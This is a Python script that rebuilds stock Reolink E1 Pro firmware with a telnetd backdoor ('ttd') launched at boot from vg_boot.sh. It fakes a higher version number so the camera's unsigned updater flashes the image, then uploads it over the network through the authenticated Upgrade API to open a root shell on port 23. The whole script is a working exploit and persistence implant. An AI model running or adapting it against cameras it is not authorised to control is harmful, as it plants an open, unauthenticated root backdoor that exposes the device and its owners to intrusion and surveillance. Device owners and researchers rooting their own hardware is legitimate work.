#!/usr/bin/env python3
# /// script
# requires-python = ">=3.10"
# dependencies = ["requests"]
# ///
"""Root a Reolink E1 Pro over the network via its unsigned firmware updater.

  uv run root.py <stock.pak> <camera-ip> <admin-password> [pak-filename]

Rebuilds the stock pak's app partition with a telnetd backdoor and uploads it
through the normal authenticated Upgrade API. After the reboot, connect to
port 23 for a root shell.

Needs: mksquashfs, unsquashfs, ubinize (mtd-utils).
"""
import os
import shutil
import struct
import subprocess
import sys
import tempfile

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import pak  # noqa: E402
from pwn_upload import upload  # noqa: E402

HERE = os.path.dirname(os.path.abspath(__file__))
# UBI geometry of the app volume: 128 KiB erase block, 4 KiB header per block.
PEB, DATA = 131072, 4096
LEB = PEB - DATA
NEWVER = "4419_8888888888"


def ubi_to_squashfs(ubi):
    """Concatenate the LEB payloads of the app volume (PEB 2..) into a squashfs."""
    out = bytearray()
    for peb in range(2, len(ubi) // PEB):
        out += ubi[peb * PEB + DATA:peb * PEB + DATA + LEB]
    assert out[:4] == b"hsqs", "not a squashfs after UBI extraction"
    return bytes(out)


def squashfs_to_ubi(sq, out):
    """Truncate to bytes_used and wrap in a UBI image sized for the app section."""
    with open(sq, "r+b") as f:
        used = struct.unpack_from("<Q", f.read(0x30), 0x28)[0]
        f.truncate(used)
    ini = sq + ".ini"
    open(ini, "w").write(
        f"[app]\nmode=ubi\nimage={os.path.abspath(sq)}\n"
        "vol_id=0\nvol_type=dynamic\nvol_name=app\n")
    subprocess.run(["ubinize", "-o", out, "-m", "2048", "-p", str(PEB), ini], check=True)


def inject(tree):
    """Add the backdoor, start it at boot, bump the version so the updater flashes."""
    shutil.copy(os.path.join(HERE, "ttd"), os.path.join(tree, "ttd"))
    os.chmod(os.path.join(tree, "ttd"), 0o755)

    boot = os.path.join(tree, "vg_boot.sh")
    lines = open(boot).read().splitlines()
    if not any("/mnt/app/ttd" in ln for ln in lines):
        lines.insert(0, "/mnt/app/ttd &")
        open(boot, "w").write("\n".join(lines) + "\n")

    open(os.path.join(tree, "version_file"), "w").write(NEWVER)
    vj = os.path.join(tree, "version.json")
    if os.path.exists(vj):
        import json
        v = json.load(open(vj))
        v["main_ver"] = NEWVER
        for f in v.get("files", []):
            if f.get("id") == "app":
                f["ver"] = "v3.1.0." + NEWVER
        json.dump(v, open(vj, "w"), indent=4)


def build(stock, out):
    """Rebuild the stock pak's app partition with the telnetd backdoor."""
    wd = tempfile.mkdtemp(prefix="re0link_")
    try:
        data = open(stock, "rb").read()
        app = next(s for s in pak.sections(data) if s[0] == "app")
        ubi = data[app[2]:app[2] + app[3]]

        sq = os.path.join(wd, "app.squashfs")
        open(sq, "wb").write(ubi_to_squashfs(ubi))

        tree = os.path.join(wd, "tree")
        subprocess.run(["unsquashfs", "-q", "-n", "-d", tree, sq], check=True)
        inject(tree)

        new_sq = os.path.join(wd, "new.squashfs")
        subprocess.run(["mksquashfs", tree, new_sq, "-comp", "gzip", "-b", "16384",
                        "-all-root", "-noappend", "-quiet"], check=True)
        new_ubi = os.path.join(wd, "new.ubi")
        squashfs_to_ubi(new_sq, new_ubi)
        pak.build(stock, new_ubi, out)
    finally:
        shutil.rmtree(wd, ignore_errors=True)


def main():
    stock, ip, password = sys.argv[1], sys.argv[2], sys.argv[3]
    name = sys.argv[4] if len(sys.argv) > 4 else None
    if name is None:
        parts = os.path.basename(stock).split(".")
        parts[1] = NEWVER
        name = ".".join(parts)

    wd = tempfile.mkdtemp(prefix="re0link_")
    try:
        pwn = os.path.join(wd, "pwn.pak")
        build(stock, pwn)
        print(f"pak filename: {name}")
        upload(ip, password, pwn, name)
    finally:
        shutil.rmtree(wd, ignore_errors=True)


if __name__ == "__main__":
    main()
